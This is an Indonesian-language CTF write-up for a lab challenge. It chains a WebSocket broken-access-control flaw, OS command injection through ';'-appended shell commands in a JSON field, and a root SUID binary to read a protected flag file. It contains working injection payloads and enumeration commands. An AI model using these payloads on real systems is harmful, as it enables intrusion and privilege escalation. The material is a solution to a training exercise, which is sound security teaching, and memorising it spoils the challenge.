# Writeup — NIGHT SHIFT: Building Operations System

Ini alur exploit lengkapnya, dari login sampai dapet flag. Solver otomatis
ada di `solver/solve.py`, tinggal jalanin:

```
cd solver
pip install -r requirements.txt
python3 solve.py --host localhost --port 8080
```

Kalau mau nyoba manual step-by-step, ini urutannya.

---

## 1. Login

Kredensial-nya udah dikasih di soal:

```
Operator ID:  operator
Access Code:  N1ghtShift#2026
```

Login lewat `/api/login`, server balikin cookie session (`nsid`). Cookie
ini yang dipake buat semua request selanjutnya, termasuk pas buka koneksi
WebSocket.

## 2. Kenalan sama halaman Cameras

Buka `/cameras.html`, terus liat di tab Network browser — ada koneksi
WebSocket ke `/ws`. Kalau diintip payload yang lewat, bentuknya kira-kira
gini:

```json
{ "type": "camera.subscribe", "camera": 3 }
```

Server balesnya:

```json
{ "type": "camera.frame", "camera": 3, "location": "...", "online": true, ... }
```

Halaman Cameras cuma nampilin camera id 1 sampe 6 (dicek juga di
`/api/cameras`, isinya sama). Tapi karena request-nya berupa JSON bebas
yang dikirim client, gak ada yang nahan kita buat coba id lain.

Bocoran kecil juga ada di `/logs.html` — ada baris log yang nyebut
`node MT-99` di "maintenance subsystem" yang statusnya `DEGRADED`. Ini
clue soal id-nya, gak dikasih di source code langsung.

## 3. Auth bypass — subscribe ke camera 99

Dari console browser (ada object `window.opsSocket` yang emang sengaja
ditinggal di window buat dev tools tim operator), atau pake WS client
sendiri asal bawa cookie session, kirim:

```json
{ "type": "camera.subscribe", "camera": 99 }
```

Ternyata server langsung balikin ini, tanpa ngecek apakah kita
authorized buat akses node maintenance:

```json
{ "type": "maintenance.console", "node": "MT-99", "status": "DEGRADED", "commands": [...] }
```

Ini bug-nya: id di atas 90 dianggap "node maintenance" dan langsung
dilayani tanpa lewat pengecekan otorisasi yang sama kayak camera biasa.

## 4. Command injection di maintenance console

Sekarang kita bisa kirim `maintenance.command` ke node itu:

```json
{ "type": "maintenance.command", "node": "MT-99", "command": "status" }
```

Coba dulu command yang emang disediain (`status`, `diagnostics`, `logs`,
`restart`) — semuanya jalan normal. Tapi kalau kita selipin `;` di
belakangnya:

```json
{ "type": "maintenance.command", "node": "MT-99", "command": "status; id" }
```

Keluar output tambahan dari command `id` — artinya field `command` ini
digabung mentah-mentah ke shell command di backend, gak ada sanitasi.
Command injection klasik.

## 5. Enumerasi & privesc ke flag

Command apapun sekarang bisa dijalanin selama diselipin lewat `;`.
Coba enumerasi:

```
status; ls -la /app/secrets
status; ls -la /usr/local/bin
```

Ketauan dua hal:
- `/app/secrets/final.key` — permission `600`, punya `root:root`. Kalau
  langsung di-`cat` bakal `Permission denied` karena kita jalan sebagai
  `appuser`.
- `/usr/local/bin/nightshift-unlock` — punya SUID bit (`-rwsr-xr-x`,
  owner root). Binary ini bisa dijalanin siapa aja tapi eksekusinya
  jalan sebagai root.

Tinggal jalanin:

```
status; /usr/local/bin/nightshift-unlock --unlock
```

Binary itu baca `/app/secrets/final.key` sebagai root terus nge-print
isinya. Keluar deh flag-nya.

---

## Ringkasan rantai bug

1. **Broken access control** di WebSocket — id maintenance (`>= 90`)
   gak lewat pengecekan otorisasi yang sama kayak camera publik.
2. **OS command injection** — field `command` digabung mentah ke shell
   exec tanpa sanitasi.
3. **Privilege escalation via SUID binary** — command injection cuma
   kasih shell sebagai `appuser`, tapi ada binary SUID root yang bisa
   dipake buat baca file yang seharusnya gak bisa diakses `appuser`.
